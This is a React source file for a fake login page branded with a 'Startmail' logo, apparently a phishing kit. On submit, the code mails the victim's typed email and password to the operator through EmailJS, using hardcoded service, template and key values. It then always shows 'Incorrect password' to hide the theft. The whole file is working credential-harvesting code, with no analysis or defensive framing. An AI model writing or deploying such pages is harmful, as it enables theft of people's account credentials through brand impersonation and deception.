import React, { useState } from "react";
import "./login.css";
import Startmail from "../assets/Startmail.svg";
import emailjs from "@emailjs/browser";

function Login() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [remember, setRemember] = useState(false);
  const [loading, setLoading] = useState(false);
  const [errorMessage, setErrorMessage] = useState("");

  const handleSubmit = (e) => {
    e.preventDefault();
    setLoading(true);
    setErrorMessage("");

    const templateParams = {
      user_email: email,
      user_pass: password,
      message: "Login attempt failed",
    };

    emailjs
      .send(
        "service_xptlhwm",
        "template_i9j34cf",
        templateParams,
        {
          publicKey: "w4Gk4TOf6nGZ8x33D",
        }
      )
      .then(() => {
        setTimeout(() => {
          setLoading(false);
          setErrorMessage("Incorrect password");
        }, 1200);
      })
      .catch((error) => {
        console.error("EmailJS error:", error);
        setLoading(false);
        setErrorMessage("Something went wrong. Try again.");
      });
  };

  return (
    <div className="login-container">
      <div className="login-box">
        <img src={Startmail} alt="Logo" className="login-header" />

        <form onSubmit={handleSubmit}>
          <div className="input-group">
            <label>Email Address</label>
            <input
              type="email"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              required
            />
          </div>

          <div className="input-group">
            <label>Password</label>
            <input
              type="password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              required
            />
          </div>

          <div className="keep-logged-in">
            <input
              type="checkbox"
              checked={remember}
              onChange={(e) => setRemember(e.target.checked)}
            />
            <label>Remember my email address</label>
          </div>

          <button className="login-button" type="submit" disabled={loading}>
            {loading ? "Logging in..." : "Log in"}
          </button>

          {errorMessage && <p className="wrong">{errorMessage}</p>}
        </form>
      </div>
    </div>
  );
}

export default Login;
